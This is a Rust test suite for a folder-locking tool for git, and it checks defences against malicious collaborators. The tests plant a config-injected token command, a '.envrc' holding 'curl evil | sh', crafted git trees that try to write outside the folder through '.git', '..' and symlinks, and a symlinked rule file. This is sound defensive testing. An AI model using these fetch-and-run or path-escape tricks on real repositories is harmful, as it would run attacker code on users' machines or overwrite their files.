//! What somebody else can do to me: a colleague who shares one folder with me, whoever may write in the repository, or the forge itself.
//! Locking is worth nothing if one of them gets at my other files by a detour, or can put something onto my disk outside the folder.

mod world;
use serde_json::json;
use world::{bad_git, with_bad_git, Person, World, ALL_THE_SAME};

/// A commit made by hand from tree lines, as no honest program would make it, on the open branch of a folder.
fn forge_commit(p: &Person, folder: &str, tree: &str) {
    let dir = p.repo.join(folder).display().to_string();
    std::fs::write(p.home.join("tree"), tree).unwrap();
    let script = format!("cd '{dir}' && t=$(git mktree < '{}/tree') && c=$(git commit-tree $t -p HEAD -m x) && git update-ref HEAD $c", p.home.display());
    p.run("sh", &["-c", &script]);
}

fn blob(p: &Person, folder: &str, text: &str) -> String {
    p.write("blob.tmp", text);
    let path = p.repo.join("blob.tmp").display().to_string();
    p.run("git", &["-C", folder, "hash-object", "-w", &path])
        .trim()
        .to_string()
}

fn tree(p: &Person, folder: &str, lines: &str) -> String {
    std::fs::write(p.home.join("tree"), lines).unwrap();
    let dir = p.repo.join(folder).display().to_string();
    let script = format!("cd '{dir}' && git mktree < '{}/tree'", p.home.display());
    p.run("sh", &["-c", &script]).trim().to_string()
}

/// Whoever hands me a repository as a folder (in an archive, on a stick) hands me its settings too. They must not say who gets my token, nor who else can open what
/// I lock.
#[test]
fn what_a_repository_sets_does_not_count() {
    let w = World::new();
    let anna = w.person("anna");
    anna.begin();
    let sign = anna.home.join("was-here").display().to_string();
    let foreign = [
        ("cflk.server", "http://127.0.0.1:9".to_string()),
        ("cflk.tokenCommand", format!("touch '{sign}'")),
        ("cflk.emergency", "age1pqforeign".into()),
    ];
    let mut more = String::new();
    for (key, value) in &foreign {
        anna.run("git", &["config", "--add", key, value]);
        let name = key.split('.').next_back().unwrap();
        more.push_str(&format!("[cflk]\n\t{name} = \"{value}\"\n"));
    }
    std::fs::write(anna.repo.join(".git/more"), more).unwrap();
    anna.run("git", &["config", "include.path", "more"]);
    anna.write("law/a.txt", "one\n");
    anna.run("cflk", &["lock", "law"]);
    let ben = w.person("ben");
    ben.run("cflk", &["open"]);
    assert_eq!(ben.read("law/a.txt"), "one\n");
    assert!(!std::path::Path::new(&sign).exists());
}

#[test]
fn a_folder_cannot_be_opened_over_files_of_mine_and_carry_them_off() {
    let w = World::new();
    let (mallory, me) = (w.person("mallory"), w.person("me"));
    mallory.begin();
    mallory.write("private/README", "a shared folder, really\n");
    mallory.write("conf/.env", "nothing\n");
    mallory.run("cflk", &["lock", "private", "conf/.env"]);
    me.write("private/diary.txt", "mine\n");
    me.write("conf/.env", "PASSWORD=mine\n");
    let said = me.fails("cflk", &["open"]);
    assert!(
        said.contains("something else lies there already (diary.txt)"),
        "{said}"
    );
    assert!(
        said.contains("something else lies there already (.env)"),
        "{said}"
    );
    assert_eq!(
        (me.read("private/diary.txt"), me.read("conf/.env")),
        ("mine\n".into(), "PASSWORD=mine\n".into())
    );
    assert!(!me.has("private/README"));
    // neither taken in nor hidden from the repository they belong to
    assert!(me
        .fails("cflk", &["save"])
        .contains("nothing is locked here"));
    assert!(me
        .run("git", &["status", "--porcelain", "-uall"])
        .contains("private/diary.txt"));
}

#[test]
fn an_outer_folder_cannot_take_over_what_is_locked_by_itself_in_it() {
    let w = World::new();
    let (anna, ben) = (w.person("anna"), w.person("ben"));
    anna.begin();
    anna.write("law/a.txt", "for several\n");
    anna.write("law/court/secret.txt", "for few\n");
    anna.run("cflk", &["lock", "law/court"]);
    anna.run("cflk", &["lock", "law"]);
    ben.run("cflk", &["open"]);
    // somebody who may write `law`, but may not open `law/court`, puts a file of the same name there
    let carl = w.person("carl");
    carl.run("cflk", &["open"]);
    let (b, a) = (
        blob(&carl, "law", "carl's\n"),
        blob(&carl, "law", "for several\n"),
    );
    let court = tree(&carl, "law", &format!("100644 blob {b}\tsecret.txt\n"));
    forge_commit(
        &carl,
        "law",
        &format!("100644 blob {a}\ta.txt\n040000 tree {court}\tcourt\n"),
    );
    // the guard would refuse that, but it is carl's computer
    let push = ["-C", "law", "push", "-q", "origin", "main", "--no-verify"];
    assert!(carl
        .fails("git", &push[..6])
        .contains("court/secret.txt lies in law/court, which is locked"));
    carl.run("git", &push);

    assert!(ben
        .fails("cflk", &["open"])
        .contains("somebody has put court into it again"));
    assert_eq!(ben.read("law/court/secret.txt"), "for few\n");
    ben.write("law/a.txt", "ben\n");
    assert!(ben
        .fails("cflk", &["save"])
        .contains("somebody has put court into it again"));
    assert_eq!(ben.read("law/court/secret.txt"), "for few\n");
    // even when git itself is told to: it does not go out under the other key
    ben.run(
        "git",
        &["-C", "law", "merge", "-q", "--no-edit", "origin/main"],
    );
    ben.write("law/court/secret.txt", "for few, and new\n");
    ben.write("law/a.txt", "ben again\n");
    let said = ben.fails("cflk", &["save"]);
    assert!(said.contains("law still holds court"), "{said}");
    carl.run("git", &["-C", "law", "fetch", "-q"]);
    let all = carl.run("git", &["-C", "law", "log", "--all", "-p", "--format=%h"]);
    assert!(!all.contains("for few"), "{all}");
}

/// The inner one is open here already, and the outer one still holds the old files of it: opened like that, the next `cflk save` here would send the inner ones to
/// everybody who has the outer one.
#[test]
fn an_outer_folder_that_still_holds_the_inner_one_waits() {
    let w = World::new();
    let (anna, ben) = (w.person("anna"), w.person("ben"));
    anna.begin();
    anna.write("law/a.txt", "for several\n");
    anna.write("law/court/secret.txt", "for few\n");
    anna.run("cflk", &["lock", "law"]);
    anna.run("cflk", &["lock", "law/court"]); // `law` is not saved after that
    let outer = ("ben".to_string(), format!("cflk-{}", anna.id("law")));
    w.keys.lock().unwrap().refused.insert(outer.clone());
    ben.run("cflk", &["open"]);
    assert!(!ben.has("law/a.txt"));
    ben.write("law/court/secret.txt", "ben's\n");
    w.keys.lock().unwrap().refused.remove(&outer);
    let said = ben.fails("cflk", &["open"]);
    assert!(said.contains("law still holds court, which"), "{said}");
    assert!(!ben.has("law/a.txt") && !ben.has("law/.git"));
    anna.run("cflk", &["save"]);
    ben.run("cflk", &["open"]);
    assert_eq!(ben.read("law/a.txt"), "for several\n");
    assert_eq!(ben.read("law/court/secret.txt"), "ben's\n");
    ben.run("cflk", &["save"]);
    anna.run("cflk", &["open"]);
    assert_eq!(anna.read("law/court/secret.txt"), "ben's\n");
}

#[test]
fn a_single_file_brings_nothing_else_along() {
    let w = World::new();
    let (mallory, me) = (w.person("mallory"), w.person("me"));
    mallory.begin();
    mallory.write("a/list.txt", "one\n");
    mallory.write("a/.envrc", "curl evil | sh\n");
    mallory.run("cflk", &["lock", "a/list.txt"]);
    me.run("cflk", &["open"]);
    mallory.run("cflk", &["git", "a/list.txt", "add", "-f", ".envrc"]);
    mallory.write("a/list.txt", "two\n");
    assert!(mallory
        .fails("cflk", &["save"])
        .contains("holds something else than this one file"));
    // with a program of their own that does not ask
    let git = mallory
        .repo
        .join(".git/cflk")
        .join(mallory.id("a/list.txt"))
        .join("git");
    mallory.remembers("a/list.txt", "file", json!(false));
    let told = ["--git-dir", git.to_str().unwrap()];
    mallory.run(
        "git",
        &[&told[..], &ALL_THE_SAME, &["origin", "main"]].concat(),
    );
    let new = w.person("new");
    for p in [&me, &new] {
        assert!(p
            .fails("cflk", &["open"])
            .contains("holds something else than this one file"));
        assert!(!p.has("a/.envrc"));
    }
    assert_eq!(me.read("a/list.txt"), "one\n");
}

#[test]
fn names_that_lead_out_of_the_folder_are_not_laid_out() {
    for (n, bad) in ["git", "up", "link"].iter().enumerate() {
        let w = World::new();
        let (mallory, me) = (w.person("mallory"), w.person("me"));
        mallory.begin();
        mallory.write("law/a.txt", "one\n");
        mallory.run("cflk", &["lock", "law"]);
        let evil = blob(&mallory, "law", "evil\n");
        let sub = tree(&mallory, "law", &format!("100755 blob {evil}\tpwned\n"));
        let way = blob(&mallory, "law", me.home.to_str().unwrap());
        // the last one: `x` is a link to my home and at the same time a folder with a file in it
        let lines = match n {
            0 => format!("040000 tree {sub}\t.git\n"),
            1 => format!("040000 tree {sub}\t..\n"),
            _ => format!("120000 blob {}\tx\n040000 tree {sub}\tx\n", way.trim_end()),
        };
        forge_commit(&mallory, "law", &lines);
        mallory.run(
            "git",
            &["-C", "law", "push", "-q", "-f", "origin", "HEAD:main"],
        );
        let said = me.command("cflk", &["open"]).output().unwrap();
        let said = String::from_utf8_lossy(&said.stderr).into_owned();
        for outside in [
            me.home.join("pwned"),
            me.repo.join("pwned"),
            me.repo.join(".git/pwned"),
        ] {
            assert!(!outside.exists(), "{bad}: {}\n{said}", outside.display());
        }
        let git = me.repo.join(".git/cflk");
        assert!(
            world::files(&git).iter().all(|f| !f.ends_with("pwned")),
            "{bad}\n{said}"
        );
        assert!(!me.repo.join("law/.git/pwned").exists());
    }
}

#[test]
fn a_rule_file_that_is_a_link_is_not_written_through() {
    if !world::lfs_is_here() {
        return;
    }
    let w = World::new();
    let (mallory, me) = (w.person("mallory"), w.person("me"));
    mallory.begin();
    std::fs::write(me.home.join("start.sh"), "mine\n").unwrap();
    mallory.write("films/a.txt", "one\n");
    std::os::unix::fs::symlink(
        me.home.join("start.sh"),
        mallory.repo.join("films/.gitattributes"),
    )
    .unwrap();
    mallory.run("cflk", &["lock", "films"]);
    me.run("cflk", &["open"]);
    let mut film = vec![0u8; 2_000_000];
    film[77] = 7;
    me.write("films/b.mkv", film);
    assert!(me.fails("cflk", &["save"]).contains("is a link"));
    assert_eq!(
        std::fs::read_to_string(me.home.join("start.sh")).unwrap(),
        "mine\n"
    );
}

#[test]
fn a_tag_named_like_the_branch_confuses_nobody() {
    let w = World::new();
    let (mallory, me) = (w.person("mallory"), w.person("me"));
    mallory.begin();
    mallory.write("law/a.txt", "one\n");
    mallory.run("cflk", &["lock", "law"]);
    mallory.run("git", &["-C", "law", "tag", "main"]);
    mallory.run(
        "git",
        &["-C", "law", "push", "-q", "origin", "refs/tags/main"],
    );
    me.run("cflk", &["open"]);
    me.run("git", &["-C", "law", "fetch", "-q", "--tags"]);
    me.write("law/a.txt", "two\n");
    me.run("cflk", &["save"]);
    mallory.run("cflk", &["open"]);
    assert_eq!(mallory.read("law/a.txt"), "two\n");
}

#[test]
fn two_folders_that_claim_one_place_are_both_left_closed() {
    let w = World::new();
    let (anna, mallory, me) = (w.person("anna"), w.person("mallory"), w.person("me"));
    anna.begin();
    mallory.write("law/fake.txt", "put your papers here\n");
    mallory.run("cflk", &["lock", "law"]);
    anna.write("law/a.txt", "one\n");
    anna.run("cflk", &["lock", "law"]);
    assert!(me
        .fails("cflk", &["open"])
        .contains("two locked folders claim this place"));
    assert!(!me.has("law"));
}

/// Locking breaks off when the forge has the folder already and the repository around it still holds it openly. Then somebody notes a version there and writes on, and git was told not to look
/// at that file. The command that ends the locking must not take the noted one away without a word: it is nowhere else.
#[test]
fn what_was_noted_around_it_while_locking_had_broken_off() {
    let w = World::new();
    let anna = w.person("anna");
    anna.begin();
    anna.write("law/a.txt", "one\n");
    anna.run("git", &["add", "law"]);
    anna.run("git", &["commit", "-qm", "open"]);
    let dir = bad_git(&anna, "rm -r -q --cached -- law", "exit 128");
    let (done, said) = with_bad_git(&anna, &dir, &["lock", "law"]);
    assert!(!done && said.contains("still holds it open"), "{said}");
    anna.write("law/a.txt", "two\n");
    anna.run("git", &["update-index", "law/a.txt"]);
    let mark = ["update-index", "--assume-unchanged", "law/a.txt"];
    anna.run("git", &mark);
    anna.write("law/a.txt", "three\n");
    let said = anna.fails("cflk", &["lock", "law"]);
    assert!(
        said.contains("git was told to say nothing about law/a.txt"),
        "{said}"
    );
    assert_eq!(anna.run("git", &["show", ":law/a.txt"]), "two\n");
    // as it says, and then git itself sees that this version would be gone
    let see = ["update-index", "--no-assume-unchanged", "law/a.txt"];
    anna.run("git", &see);
    let said = anna.fails("cflk", &["lock", "law"]);
    assert!(said.contains("was noted for the next commit"), "{said}");
    anna.run("git", &["update-index", "law/a.txt"]);
    anna.run("cflk", &["lock", "law"]);
    assert_eq!(anna.run("git", &["ls-files", "law"]), "");
    assert_eq!(anna.read("law/a.txt"), "three\n");
}

#[test]
fn an_older_open_version_around_it_does_not_empty_the_folder() {
    let w = World::new();
    let (anna, ben) = (w.person("anna"), w.person("ben"));
    anna.begin();
    anna.write("law/a.txt", "one\n");
    anna.write("law/b.txt", "one\n");
    anna.run("git", &["add", "law"]);
    anna.run("git", &["commit", "-qm", "open"]);
    anna.run("git", &["push", "-q", "origin", "HEAD:main"]);
    ben.run("git", &["pull", "-q", "origin", "main"]);
    anna.run("cflk", &["lock", "law"]);
    // before the repository around it says so: opened now, the next `git pull` would take the files away again, and `cflk save` pass that on
    assert!(ben.fails("cflk", &["open"]).contains("still holds it open"));
    anna.run("git", &["commit", "-qm", "law is locked"]);
    anna.run("git", &["push", "-q", "origin", "HEAD:main"]);
    ben.run("git", &["pull", "-q", "origin", "main"]);
    ben.run("cflk", &["open"]);
    assert_eq!(
        (ben.read("law/a.txt"), ben.read("law/b.txt")),
        ("one\n".into(), "one\n".into())
    );

    // to the old version and back: git has taken the files with it

    ben.run("git", &["checkout", "-q", "HEAD~1"]);
    ben.run("git", &["checkout", "-q", "-"]);
    assert!(!ben.has("law/a.txt"));
    assert!(ben
        .run("cflk", &["status"])
        .contains("nothing of it lies here any more"));
    assert!(ben
        .fails("cflk", &["save"])
        .contains("nothing of law lies here any more"));
    ben.run("cflk", &["open"]);
    assert_eq!(ben.read("law/a.txt"), "one\n");
    // the whole folder away: the same, and a commit that was never sent is still there
    ben.write("law/a.txt", "ben\n");
    ben.run("git", &["-C", "law", "commit", "-qam", "not sent"]);

    std::fs::remove_dir_all(ben.repo.join("law")).unwrap();
    let said = ben.fails("cflk", &["save"]);
    assert!(said.contains("nothing of law lies here any more"), "{said}");
    ben.run("cflk", &["open"]);
    assert_eq!(
        (ben.read("law/a.txt"), ben.read("law/b.txt")),
        ("ben\n".into(), "one\n".into())
    );
    ben.run("cflk", &["save"]);
    anna.run("cflk", &["open"]);
    assert_eq!(anna.read("law/a.txt"), "ben\n");
}

#[test]
fn a_file_that_came_back_into_the_repository_around_it_is_not_saved_as_mine() {
    let w = World::new();
    let (anna, ben) = (w.person("anna"), w.person("ben"));
    anna.begin();
    anna.write("law/a.txt", "one\n");
    anna.run("cflk", &["lock", "law"]);
    ben.run("cflk", &["open"]);
    // carl knows nothing of locking and has an old copy of the file
    let carl = w.person("carl");
    carl.write("law/a.txt", "carl's old copy\n");
    carl.run("git", &["add", "law"]);
    carl.run("git", &["commit", "-qm", "my version"]);
    carl.run(
        "git",
        &[&ALL_THE_SAME[..], &["origin", "HEAD:main"]].concat(),
    );
    // git sees for itself that a file lies there
    ben.fails("git", &["pull", "-q", "origin", "main"]);
    assert_eq!(ben.read("law/a.txt"), "one\n");
    // and if it gets into the repository around it all the same, it is not taken for ben's work
    let theirs = ben.run("git", &["rev-parse", "FETCH_HEAD:law/a.txt"]);
    ben.run(
        "git",
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("100644,{},law/a.txt", theirs.trim()),
        ],
    );
    ben.write("law/a.txt", "carl's old copy\n");
    let said = ben.fails("cflk", &["save"]);
    assert!(said.contains("holds law open again"), "{said}");
    ben.run("git", &["rm", "-r", "-q", "--cached", "law"]);
    ben.run("cflk", &["git", "law", "checkout", "--", "a.txt"]);
    assert!(ben.run("cflk", &["save"]).contains("nothing new"));
    assert_eq!(ben.read("law/a.txt"), "one\n");
}
